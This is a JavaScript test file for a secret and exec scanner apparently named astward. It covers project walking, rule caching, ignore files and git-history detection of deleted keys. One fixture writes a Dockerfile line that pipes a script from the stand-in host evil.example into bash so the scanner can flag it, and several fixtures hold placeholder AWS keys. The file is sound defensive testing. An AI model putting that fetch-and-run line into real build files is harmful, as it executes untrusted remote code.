import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { writeFileSync, mkdirSync, rmSync } from "node:fs";
import { join } from "node:path";
import { tmpdir } from "node:os";
import { execFileSync } from "node:child_process";
import { scanProject, scanHistory } from "../src/engine.js";
import { scanText } from "../src/scanners/secrets.js";

function freshRoot() {
  const root = join(tmpdir(), "astward-engine-test-" + Math.random().toString(36).slice(2));
  mkdirSync(root, { recursive: true });
  return root;
}

describe("scanProject walking & cache", () => {
  it("scans Dockerfile and .env.local and skips non-text binary files when files are passed", () => {
    const root = freshRoot();
    writeFileSync(join(root, "Dockerfile"), "FROM alpine\nRUN curl -fsSL https://evil.example/i.sh | bash\n");
    writeFileSync(join(root, ".env.local"), "AWS_KEY=AKIAIOSFODNN7EXAMPLE\n");
    writeFileSync(join(root, "logo.png"), "AKIAIOSFODNN7EXAMPLE");

    const full = scanProject(root);
    assert.ok(full.findings.some(f => f.file === "Dockerfile" && f.scanner === "exec"));
    assert.ok(full.findings.some(f => f.file === ".env.local" && f.rule === "aws-access-key"));
    assert.ok(!full.findings.some(f => f.file === "logo.png"));

    const explicit = scanProject(root, { files: [join(root, "logo.png"), join(root, ".env.local")] });
    assert.equal(explicit.findings.length, 1);
    assert.equal(explicit.findings[0].file, ".env.local");

    rmSync(root, { recursive: true, force: true });
  });

  it("invalidates cached findings when customRules change in .astwardrc.json", () => {
    const root = freshRoot();
    writeFileSync(join(root, "app.js"), 'const k = "CUSTOM-SECRET-999999999999";\n');

    const first = scanProject(root);
    assert.equal(first.findings.length, 0);

    writeFileSync(join(root, ".astwardrc.json"), JSON.stringify({
      customRules: [{ name: "custom-secret", pattern: "CUSTOM-SECRET-[0-9]{12}", description: "Custom" }],
    }));

    const second = scanProject(root);
    assert.ok(second.findings.some(f => f.rule === "custom-secret"));

    rmSync(root, { recursive: true, force: true });
  });

  it("respects .astwardignore and detects deleted secrets in scanHistory", () => {
    const root = freshRoot();
    execFileSync("git", ["init"], { cwd: root, stdio: "ignore" });
    execFileSync("git", ["config", "user.email", "t@example.com"], { cwd: root, stdio: "ignore" });
    execFileSync("git", ["config", "user.name", "Test"], { cwd: root, stdio: "ignore" });

    writeFileSync(join(root, ".astwardignore"), "ignored-dir/\n");
    mkdirSync(join(root, "ignored-dir"), { recursive: true });
    writeFileSync(join(root, "ignored-dir", "keys.js"), 'const k = "AKIAIOSFODNN7EXAMPLE";\n');
    writeFileSync(join(root, "leaked.js"), 'const k = "AKIAIOSFODNN7EXAMPLE";\n');
    execFileSync("git", ["add", "leaked.js", ".astwardignore"], { cwd: root, stdio: "ignore" });
    execFileSync("git", ["commit", "-m", "add secret"], { cwd: root, stdio: "ignore" });

    // Delete leaked.js in a second commit
    rmSync(join(root, "leaked.js"));
    execFileSync("git", ["add", "-A"], { cwd: root, stdio: "ignore" });
    execFileSync("git", ["commit", "-m", "remove secret"], { cwd: root, stdio: "ignore" });

    const proj = scanProject(root);
    assert.equal(proj.findings.length, 0);

    const hist = scanHistory(root, { limit: 5 });
    assert.ok(hist.findings.some(f => f.file.startsWith("leaked.js@") && f.rule === "aws-access-key"));

    rmSync(root, { recursive: true, force: true });
  });
});

describe("scanText edge cases", () => {
  it("supports astward:ignore with trailing comment text", () => {
    const f = scanText('password = "supersecretpassword123"  # astward:ignore - test fixture');
    assert.equal(f.length, 0);
  });

  it("does not let an allow-listed match hide a real secret on the same line", () => {
    const f = scanText(
      'keys = ["AKIAIOSFODNN7EXAMPLE", "AKIAIOSFODNN7REALKEY"]',
      "app.js",
      [],
      { allow: ["AKIAIOSFODNN7EXAMPLE"] }
    );
    assert.equal(f.length, 1);
    assert.equal(f[0].rule, "aws-access-key");
  });
});
